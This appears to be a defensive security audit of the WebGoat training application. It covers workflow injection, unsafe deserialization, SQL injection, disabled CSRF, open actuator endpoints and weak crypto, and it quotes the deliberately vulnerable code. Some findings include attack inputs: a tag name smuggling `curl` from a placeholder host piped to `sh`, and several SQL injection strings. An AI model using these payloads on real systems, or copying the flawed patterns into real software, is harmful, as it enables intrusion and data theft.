
## .github/workflows/build.yml

### [MEDIUM] Workflow runs with excessive default GITHUB_TOKEN permissions
- **File**: `.github/workflows/build.yml:1`
- **CWE**: CWE-269
- **Evidence**:
```yaml
name: "Main / Pull requests build"
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
    push:
        branches:
            - main

jobs:
    pre-commit:
```
- **Explanation**: Neither the workflow nor any job declares a `permissions:` block, so every job receives the `GITHUB_TOKEN` with whatever the repository/organization default is — which on a very large number of repos/orgs is still **read/write** (legacy default) rather than read-only. This workflow is not a passive build: it executes attacker-influenced code, namely `pre-commit` hooks driven by the repository's `.pre-commit-config.yaml`, the local composite action `./.github/actions/java-setup` resolved from the checked-out tree, and `mvn verify` (arbitrary Maven plugins/lifecycle bindings). Any code path that can get a pull request or branch into this workflow executes with that broad token and can therefore write to repository contents, modify issues/PRs, publish packages, or tamper with checks and releases. The fix is an explicit least-privilege block at the top of the file (e.g. `permissions: contents: read`) with narrower per-job escalation only where a job actually needs write access.

### [MEDIUM] Third-party actions pinned to mutable tags instead of immutable SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```yaml
            -   name: Pre-commit checks
                uses: pre-commit/action@v3.0.1
            -   name: pre-commit-c-lite
                uses: pre-commit-ci/lite-action@v1.2.0
                if: always()
```
- **Explanation**: The action references `actions/checkout@v7`, `actions/setup-python@v7`, `pre-commit/action@v3.0.1`, and `pre-commit-ci/lite-action@v1.2.0` are all resolved by **mutable Git tag names**. Tags are not cryptographic references — anyone who can move the tag (a compromised upstream maintainer account, a takeover of an abandoned repo, or a forced tag push) can silently repoint it at arbitrary code. Because these steps run inside jobs that hold the `GITHUB_TOKEN` and have the full source tree checked out, the substituted code executes with build-time privileges and can exfiltrate the token, inject backdoors into the artifacts produced by `mvn verify`, or push modified commits (the `pre-commit-ci/lite-action` step is explicitly designed to commit and push fixes). Pin all third-party actions to a full commit SHA (`user/action@<40-char-sha>`) and manage the pin with Dependabot/Renovate so supply-chain drift is reviewable.

## .github/workflows/release.yml

### [HIGH] Workflow script injection via `github.ref_name` in `run` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-94 (OS command injection through unsanitized workflow expression)
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: "Build with Maven"
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `${{ github.ref_name }}` is interpolated textually into the shell script before bash executes it, so the tag name is parsed by the shell as code. Git ref names forbid spaces and newlines but allow `$`, `(`, `)`, `;`, `|`, `&` and backticks, so an attacker who can push a `v*` tag (any account with write access, or a compromised maintainer token) can create a tag such as `v1.0;curl${IFS}http://evil/x.sh|sh` (using `${IFS}` in place of the forbidden space). When the tag push triggers this pipeline, the payload is executed on the GitHub-hosted runner in the `release` job. Because the same job has `permissions: contents: write` and `actions/checkout` stores the job's `GITHUB_TOKEN` in the repository's git config (`http.https://github.com/.extraheader`, trivially recoverable by shell commands), the injected code can exfiltrate the source tree and the token, then write/push content to the repository and poison the artifacts released by this very pipeline. The unsanitized value is additionally flowed into `mvn -DnewVersion=...` (line 30), the release file glob (line 42) and the Docker tags/build-args (lines 68–84), widening the injection surface. The fix is to pass the value through an environment variable (`env:` at step level, then `"$REF_NAME"` inside the script) instead of `${{ }}` interpolation.

### [LOW] Third-party actions referenced by mutable tag instead of immutable commit SHA
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
```
- **Explanation**: Several actions in this workflow are pinned only to mutable version tags (`actions/checkout@v7`, `softprops/action-gh-release@v3`, `docker/build-push-action@v7.3.0`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`). Tags are movable references, so if any of these upstream repositories is compromised (or a tag is force-pushed/re-pointed), arbitrary code from it runs inside this job with the `GITHUB_TOKEN` (`contents: write`, `pull-requests: write`) and with `secrets.DOCKERHUB_USERNAME` / `secrets.DOCKERHUB_TOKEN` in scope, enabling repository tampering and Docker Hub image supply-chain compromise. Pinning to a full commit SHA (with a dependency manager such as Dependabot/Renovate updating the SHA) removes this trust in mutable refs.

## Dockerfile

### [LOW] Base image referenced by mutable tag (no digest pinning)
- **File**: `Dockerfile:2`
- **CWE**: CWE-829
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The image is referenced by a mutable moving tag (`25-jdk-noble`) instead of an immutable content digest (`@sha256:...`). Anyone who can push to that tag on Docker Hub — or anyone who compromises a mirror/registry along the build path — can replace the toolchain the application is compiled and packaged against with a backdoored JDK/glibc layer. Because the resulting image silently contains that code and is later deployed as `webgoat.jar`, the compromise is invisible to rebuilds: the same commit produces different, potentially malicious binaries over time. This also defeats reproducible builds and makes it impossible to verify that a running container matches a reviewed artifact. Pinning the digest (and ideally scanning/signing the result) removes this untrusted, mutable input from the build.

### [LOW] JVM module encapsulation disabled for all untrusted code via broad `--add-opens`
- **File**: `Dockerfile:25`
- **CWE**: CWE-693
- **Explanation**: Lines 25–35 open internal JDK packages (`java.base/java.lang`, `java.base/java.io`, `java.base/java.util`, `java.base/sun.nio.ch`, `java.desktop/java.beans`, …) to `ALL-UNNAMED`, i.e. to *every* non-modular classpath component, including classes an attacker can get loaded at runtime (WebGoat's own lessons let users upload/compile Java classes and feed it serialized objects). Java's module barriers are one of the few runtime mitigations that stop reflection-driven gadget chains: with `java.base/java.lang` and `java.base/java.io` opened, reflective payloads can reach private members of core classes (e.g. `Runtime`, `ClassLoader`, `ObjectInputStream`/`ObjectOutputStream` internals, `ProcessBuilder`, `File`), turning what would normally fail with `InaccessibleObjectException` into full code execution or file read/write. Opening `sun.nio.ch` additionally exposes low-level channel/socket internals for hijacking I/O of other components. These flags should be narrowed to the exact package/open pair a library actually needs (or removed) so that a single application-layer injection does not automatically obtain JVM-internal reflection primitives.

## pom.xml

## Vulnerability Review — `pom.xml`

### [HIGH] Vulnerable XStream version with known deserialization RCE
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
      <xstream.version>1.4.5</xstream.version>
```
and its wiring into the runtime classpath:
```
        <dependency>
          <groupId>com.thoughtworks.xstream</groupId>
          <artifactId>xstream</artifactId>
          <version>${xstream.version}</version>
        </dependency>
```
```
        <dependency>
          <groupId>com.thoughtworks.xstream</groupId>
          <artifactId>xstream</artifactId>
        </dependency>
```
- **Explanation**: XStream 1.4.5 (2016) is hundreds of releases behind the secured line and is affected by a very large set of published arbitrary-code-execution advisories (e.g. the CVE‑2021‑21344 … CVE‑2021‑39151 batches covering `EventHandler`, `DynamicProxy`, `ProcessBuilder`, `JdbcRowSetImpl`, `ImageIO`, `Scripts`, class‑loader and `PriorityQueue`/`TreeMap` conversion gadgets, plus the older `sorted-set`/`InvocationHandler` chains). Because `com.thoughtworks.xstream:xstream` is declared as a **compile/runtime** dependency of the shipped application jar, any code path that hands attacker-controlled XML to an `XStream` instance (WebGoat's own "Deserialization"/"XML" lessons and any other untrusted-XML consumer) yields full remote code execution in the JVM. The library also carries no security default (no `XStream.addPermission`/`NoTypePermission` hardening in 1.4.5), so a single `fromXML(request)` call is enough. Remediation: upgrade to the latest 1.4.x (≥1.4.21) and configure an explicit type-permission/allow-list, or replace the deserializer.

---

### [MEDIUM] End-of-life JWT library (jjwt 0.9.1)
- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```
      <jjwt.version>0.9.1</jjwt.version>
```
consumed at:
```
        <dependency>
          <groupId>io.jsonwebtoken</groupId>
          <artifactId>jjwt</artifactId>
          <version>${jjwt.version}</version>
        </dependency>
```
- **Explanation**: `io.jsonwebtoken:jjwt:0.9.1` is the monolithic 2018 artifact, long superseded by the modular `jjwt-api/impl/jackson` line and unmaintained. It (a) transitively drags in a very old Jackson 2 databind, (b) offers only the deprecated, unsafe `setSigningKey(String)` / `signWith(SignatureAlgorithm, String)` API which base64‑decodes the *caller-supplied* secret string (leading to weak/short HMAC keys in practice) and (c) has no support for the modern, safer key-wrapping, `JWSVerificationKeySelector`/`unsecuredJWT`-rejection and algorithm-constraining APIs that were added precisely to stop `alg` confusion and "none"-alg attacks. Any token verification built on this version is prone to key/algorithm mishandling, allowing signature bypass and privilege escalation. Remediation: migrate to `jjwt-api`/`jjwt-impl`/`jjwt-jackson` ≥0.13 with explicit `JWSAlgorithm`/`Key` verification.

---

### [LOW] Test-only WireMock distribution shipped on the runtime classpath
- **File**: `pom.xml:433`
- **CWE**: CWE-1104
- **Evidence**:
```
        <dependency>
          <groupId>org.wiremock</groupId>
          <artifactId>wiremock-standalone</artifactId>
        </dependency>
```
- **Explanation**: Unlike the other test tooling in this POM (RestAssured, Playwright, Spring test starters — all correctly tagged `<scope>test</scope>`), `wiremock-standalone` has **no scope**, so it defaults to `compile` and is packaged into the executable Spring Boot jar. WireMock-standalone embeds a full Jetty servlet container, stub-management/metadata APIs and file-based response serving in the production artifact: it enlarges the attack surface (any classpath reflection/scanning gadget, additional transitive CVEs, and an accidental embedded HTTP server), and its auto-configured stub endpoints could be reachable if it is ever started programmatically. Remediation: add `<scope>test</scope>` (or move it to `dependencyManagement` + test-scoped usage only).

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Unsafe Deserialization of Untrusted Data Leading to Remote Code Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
  /**
   * Execute a task when de-serializing a saved or received object.
   */
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
...
    // condition is here to prevent you from destroying the goat altogether
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: `VulnerableTaskHolder` is `Serializable` and its custom `readObject` performs side effects using the field values that were just restored from the byte stream. Any component that de-serializes attacker-controlled bytes into this class (an HTTP session/cookie, a saved task file, a queue, an RMI/JMX payload) hands the attacker direct control over `taskName` / `taskAction`, and those values are passed straight to `Runtime.getRuntime().exec(taskAction)` — arbitrary OS command execution as the application user.

  The guard at lines 63-64 provides no security value: it is a purely lexical prefix/length check, not an allow-list of safe commands. Because `Runtime.exec(String)` uses `StringTokenizer`-based splitting on whitespace, arguments can be smuggled in, and the "protection" can be trivially bypassed (e.g. `ping -c 1 localhost;...` is still rejected, but `sleep`/`ping`-prefixed commands already run an OS process, and the same deserialization gadget can be reached via any other `Serializable`/gadget chain on the classpath). The `requestedExecutionTime` check at lines 54-60 is also attacker-controlled and can simply be set to the current time. Impact is full compromise of confidentiality, integrity and availability of the host, plus lateral movement from the server's credentials.

  Remediation: never de-serialize untrusted data and never derive process arguments from it. Replace the serialized task with a signed/HMAC-protected, schema-validated token (e.g. JSON/JWT), use an allow-list of discrete command identifiers with `ProcessBuilder` argument arrays, and apply `ObjectInputFilter`/`serialFilter` (JEP 290) if Java serialization must remain.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled for state-changing, session-authenticated endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: The application uses cookie/session-based authentication (`formLogin` with `JSESSIONID`, `logout().deleteCookies("JSESSIONID")`) and exposes numerous state-changing MVC/REST endpoints (`/register.mvc`, `/service/admin/**`, lesson services), yet CSRF tokens are turned off for the entire filter chain. An attacker hosts a page with an auto-submitting form/img/POST to any authenticated WebGoat endpoint; when a logged-in user visits it, the browser attaches the session cookie and the request executes with the victim's privileges (account registration/modification, admin actions for a `WEBGOAT_ADMIN` session, arbitrary lesson data mutation). This fully bypasses the access control on `/service/admin/**` since authorization is only authority-based and the browser supplies credentials automatically.

### [HIGH] Actuator endpoints exposed unauthenticated
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
                        "/proxy.pac",
                        "/registration",
                        "/register.mvc",
                        "/actuator/**")
                    .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints are placed in the `permitAll()` matcher, so anonymous users can reach `/actuator/env`, `/actuator/configprops`, `/actuator/beans`, `/actuator/mappings`, `/actuator/heapdump` and (if exposed/shown) `/actuator/logfile`, `/actuator/threaddump`. This leaks datasource URLs and credentials, secrets and internal configuration, the full URL mapping (useful for further attacks), and heap dumps from which in-memory secrets, session tokens and user passwords can be extracted with offline tools. Any unauthenticated attacker gains a full reconnaissance/credential-theft foothold without needing to log in.

### [HIGH] Plaintext password storage/comparison via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96`
- **CWE**: CWE-916
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: This `@Bean` is picked up as the `PasswordEncoder` for the `UserDetailsService` registered in `configureGlobal`, so all user passwords are stored and compared in cleartext. Any disclosure of the user store (database dump, backup file, SQL injection elsewhere, or the `/actuator/**` exposure above) yields immediately usable credentials, and users' reused passwords are compromised on other systems. There is also no salting/hashing, so identical passwords are trivially detectable and offline cracking cost is zero.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling the header writer removes `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options: nosniff`, `Content-Security-Policy`, `Cache-Control: no-store` and `Strict-Transport-Security`. The application is missing clickjacking protection, so an attacker can transparently overlay the login page or authenticated lesson/admin UI in an iframe and drive the victim into performing state-changing actions (particularly effective because CSRF protection is also disabled, line 71). MIME-sniffing of user-controlled responses and caching of authenticated pages are also permitted.

### [MEDIUM] Unauthenticated mailbox write endpoint allows arbitrary message injection
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```java
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The `POST /mail` route is opened to anonymous callers, and nothing in the filter chain binds the message to the caller's identity. Anyone on the network can POST mail bodies to any recipient without credentials, enabling mailbox flooding/spam, and forged messages that appear to originate from the WebGoat server itself (used for in-app phishing/social-engineering lessons or to poison a victim's inbox). Combined with the disabled CSRF protection, a malicious web page can also silently post mail through a victim's browser. A per-request shared secret or an authenticated/machine identity should be required instead of a blanket `permitAll()`.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken Access Control – `DELETE /mail` purges every user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The handler takes no `Authentication` parameter and never scopes the operation to the caller. `mailboxRepository.deleteAll()` deletes **every** `Email` row in the datastore, not just the requesting user's mail (the read path on line 38 correctly uses `findByRecipientOrderByTimeDesc(username)`). Any authenticated session (and, if `/mail` is not in the authenticated matcher list, any unauthenticated visitor) can issue `DELETE /mail` and permanently destroy all mail for all users — including security-relevant mail that lessons deliver (credentials, tokens, verification links). This is destructive data loss and an availability/integrity impact on the whole multi-user application.

### [MEDIUM] Missing Authorization / User-Controlled Recipient – anyone can mail any user
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-639
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The `recipient` field is taken verbatim from the request body and there is no check that the caller is entitled to write into that mailbox. Because `Email` carries no server-derived sender identity, an attacker can POST `{"recipient":"tomcat","title":"WebGoat Security","body":"..."}` and have it rendered inside the victim's mailbox as if it were a system/lesson message. This enables in-application phishing and credential/token harvesting against any other user (the mailbox is presented as trusted lesson output), as well as unlimited mailbox spam filling other users' storage.

### [MEDIUM] Mass Assignment – client-controlled entity identity and state fields on `POST /mail`
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:60`
- **CWE**: CWE-915
- **Evidence**:
```java
  public void sendEmail(@RequestBody Email email) {
```
- **Explanation**: The JPA entity itself is used as the request DTO. As the comment on lines 61‑62 states, deserialization goes through the all-args constructor, so *every* constructor parameter — including the `id` primary key and the `read` flag — is populated from attacker-supplied JSON. Only `time` is overwritten server-side. An attacker can therefore supply an existing `id` belonging to another user's (or a lesson's) email; `mailboxRepository.save(email)` then performs a merge and overwrites that record's `recipient`, `title` and `body`, i.e. silently rewriting a message that belongs to a different mailbox, or planting a forged "read" state to hide legitimate lesson mail. The fix is a dedicated request DTO exposing only `recipient`/`title`/`body`, with identity fields ignored.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL Injection via username in `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
    private void createLessonsForUser(WebGoatUser webGoatUser) {
      jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
      flywayLessons.apply(webGoatUser.getUsername()).migrate();
    }
```
- **Explanation**: The username — which is fully attacker-controlled at registration — is concatenated directly into a native SQL statement executed with `JdbcTemplate.execute()` (no bind parameters, no quoting/escaping). The value is only wrapped in double quotes, so a username containing a double quote breaks out of the identifier context, e.g. `pwn"; DROP TABLE users; --` or `pwn" authorization dba; CREATE TABLE evil(x int); --`. On drivers that permit stacked statements (H2/PostgreSQL allow this via simple `Statement.execute`), the attacker achieves arbitrary SQL execution in the context of the highly privileged `dba`/superuser connection: exfiltration of all users and their plaintext passwords, modification of lesson data, or — with PostgreSQL/H2 features — OS command execution (`CREATE ALIAS ... AS 'java.lang.Runtime.getRuntime().exec(...)'`, `CSVREAD`). Even where stacking is blocked, the injected identifier can still be used to inject schema/object names and abuse the `authorization dba` clause to create objects owned by the superuser.

### [HIGH] Plaintext password storage (NoOp password encoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
    public void resetPassword(String username, String newPassword) {
      WebGoatUser existing = userRepository.findByUsername(username);
      if (existing == null) {
        throw new UsernameNotFoundException("User not found: " + username);
      }
      userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
    }
```
- **Explanation**: Passwords are persisted verbatim because authentication is wired to `NoOpPasswordEncoder` (stated in the Javadoc above). Any disclosure of the user store — SQL injection as above, a database backup, `getAllUsers()` being rendered by a controller, or an error/stack trace — immediately yields every account's usable credential, and users typically reuse these passwords elsewhere, enabling lateral account takeover. Additionally, `getAllUsers()` at line 82-84 returns the full `WebGoatUser` entities, i.e. plaintext passwords, to any caller of that service method. Passwords must be hashed with a strong adaptive KDF (BCrypt/Argon2/PBKDF2) and never serialized to clients.

### [MEDIUM] Unvalidated password change / account takeover in `addUser`
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:44`
- **CWE**: CWE-287
- **Evidence**:
```
    public void addUser(String username, String password) {
      // get user if there exists one by the name
      var userAlreadyExists = userRepository.existsByUsername(username);
      var webGoatUser = userRepository.save(new WebGoatUser(username, password));

      if (!userAlreadyExists) {
```
- **Explanation**: `userRepository.save(...)` is executed unconditionally *before* the `userAlreadyExists` flag is used, so the guard only protects progress/lesson/email creation — it does not prevent the registration flow from writing a credential record for a username that already exists. Depending on the `WebGoatUser` mapping (identifier generation / unique constraints) this either overwrites the victim's credential row or creates a second row with the same username, letting an attacker reset or hijack any existing account by simply re-registering its name (no proof of prior password, no token). The registration entry point must reject existing usernames outright and use a verified password-reset flow for changes.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication Bypass via Presence-Check Logic in `verifyAccount`
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The only real constraint enforced on the submitted map is its size (`== 2`). The two answer comparisons are guarded by `containsKey(...)`, so they are *skipped entirely* when the keys are absent. An attacker can therefore POST any two arbitrary parameters (e.g. `secQuestion99=x&foo=y`, or `a=1&b=2`), the size check passes, neither answer check is evaluated, and the method returns `true` — full account-verification bypass with zero knowledge of the secret answers. The method must compare the required keys and assert equality (fail-closed), not conditionally skip validation.

### [HIGH] `userId` Parameter Ignored — Verification Always Against Hardcoded Account (Broken Access Control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-863
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
```
- **Explanation**: The `userId` supplied by the caller is never used; every lookup goes to `secQuestionStore.get(verifyUserId)` where `verifyUserId` is a compile-time constant. The check therefore validates the requester against the single hard-coded identity `1223445` no matter which account the caller claims. Combined with the bypass above, an attacker can invoke verification for an arbitrary user id (e.g. an administrator's id) and have it succeed, defeating any authorization decision the calling lesson makes on the return value. The identity under test must be resolved from the authenticated session, not from a constant, and the caller-supplied id must be bound to it.

### [MEDIUM] Hardcoded Account Identifier and Security-Answer "Credentials" in Source
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:14`
- **CWE**: CWE-798
- **Evidence**:
```java
  // simulating database storage of verification credentials
  private static final Integer verifyUserId = 1223445;
  private static final Map<String, String> userSecQuestions = new HashMap<>();

  static {
    userSecQuestions.put("secQuestion0", "Dr. Watson");
    userSecQuestions.put("secQuestion1", "Baker Street");
  }
```
- **Explanation**: The protected account id and its second-factor answers are embedded as constants in the class. Anyone with read access to the repository, build artifact, or decompiled jar obtains the complete credential set needed to pass `verifyAccount` (and `didUserLikelylCheat`), so the secret-questions factor provides no real protection. Secrets of this kind must be sourced from a protected store and stored salted/hashed rather than as plaintext constants.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection in credential check (string concatenation into prepared statement)
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```
    try (var connection = dataSource.getConnection()) {
      PreparedStatement statement =
          connection.prepareStatement(
              "select password from challenge_users where userid = '"
                  + username_login
                  + "' and password = '"
                  + password_login
                  + "'");
      ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the SQL text is built by direct string concatenation of the request parameters `username_login` and `password_login`, so no parameterization actually occurs — the driver parses the fully assembled string. The controller only enforces that the username is literally `"Larry"`, which is not a restriction on the query structure, so an attacker only needs to inject through `password_login`. Posting `username_login=Larry&password_login=' OR '1'='1` yields `... where userid = 'Larry' and password = '' OR '1'='1'`, which returns a row and satisfies `resultSet.next()`, granting the "success" response and leaking the challenge flag (authentication bypass). Variants such as `' UNION SELECT ...` or time-based payloads (`' AND SLEEP(5)--`) allow arbitrary data extraction from, or blind inference against, the backing database (including other users' credentials in `challenge_users`), and depending on the JDBC user's privileges could extend to broader database compromise. The fix is to use real bind parameters: `prepareStatement("select password from challenge_users where userid = ? and password = ?")` with `statement.setString(1, ...)` / `setString(2, ...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent (Fermat primes incl. e = 3) used for generated key pairs
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:39`
- **CWE**: CWE-326
- **Evidence**:
```java
  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
    keyPairGenerator.initialize(kpgSpec);
```
with
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };
```
- **Explanation**: Every key pair produced by this utility is generated with a randomly chosen Fermat-prime exponent, including `e = 3` and `e = 5`. A public exponent of 3 gives an attacker a very small RSA exponent, which is a well-known cryptographic weakness:

  * Short-message / small-exponent recovery: when the same (short or low-entropy) value is signed/encrypted under `e = 3` across different moduli or with predictable padding, the attacker can recover the plaintext directly by taking an integer cube root (`m^3 < N`), defeating the padding.
  * Håstad's broadcast attack and Coppersmith/low-exponent lattice attacks apply whenever the exponent is that small and messages are related.
  * Bleichenbacher-style forgery attacks exist specifically against verifiers that process `e = 3` signatures with lax padding checks — relevant here because the generated keys are the ones whose signatures are validated by `verifyMessage()` / `verifyAssignment()`, which accept attacker-supplied Base64 signature blobs (`instance.verify(decodedSignature)` on raw, unparsed DER).

  The result is that an attacker can potentially forge or recover data protected by these keys, or recover signed values (e.g. the modulus submitted in the assignment) without holding the private key. Using a standard, well-vetted exponent (65537) — as the commented-out `keyPairGenerator.initialize(2048)` line would do — avoids the entire class of low-exponent attacks.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of the broken MD5 hash algorithm for secret/credential hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **Evidence**:
```
        MessageDigest md = MessageDigest.getInstance("MD5");
        md.update(secret.getBytes());
        byte[] digest = md.digest();
        md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint publishes the MD5 digest of a secret, and the same primitive (`getHash`/`MessageDigest`) is used to protect the secret material. MD5 is cryptographically broken (practical collision attacks, no salt, no key-stretching, extremely fast on GPU hardware). Because the secret is drawn from a hardcoded five-entry dictionary (`SECRETS`, line 28) that is fully contained in the class file, an attacker can compute the MD5 of all five candidates offline in microseconds and immediately recover the plaintext secret corresponding to the published hash — no cracking effort is required at all. Any system relying on this pattern (MD5 of a low-entropy value) leaks the secret instantly. The same weak-unsalted-dictionary-hash weakness applies to the SHA-256 path at line 56, which is only marginally harder to invert for a 5-word secret space.

### [LOW] Non-cryptographic PRNG (`java.util.Random`) used to select secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **Evidence**:
```
        String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
(and the identical construct at line 55)
- **Explanation**: `java.util.Random` is a 48-bit linear congruential generator seeded from the current time; it is not cryptographically secure. An attacker who observes generated values (or can approximate server start/request time) can reconstruct the seed and predict all subsequent selections. Here it determines which secret the server hashes and stores in the session (`md5Secret` / `sha256Secret`), so the "random" secret that must be guessed to pass the assignment check is predictable rather than unpredictable. `java.security.SecureRandom` should be used for any value with a security purpose (and, ideally, a per-session high-entropy secret instead of a fixed public dictionary).

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [LOW] Log injection (log forging) via unsanitized user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **CWE**: CWE-117
- **Evidence**:
```java
      if (!DatatypeConverter.printHexBinary(rsaPubKey.getModulus().toByteArray())
          .equals(tempModulus.toUpperCase())) {
        log.warn("modulus {} incorrect", modulus);
        return failed(this).feedback("crypto-signing.modulusnotok").build();
      }
```
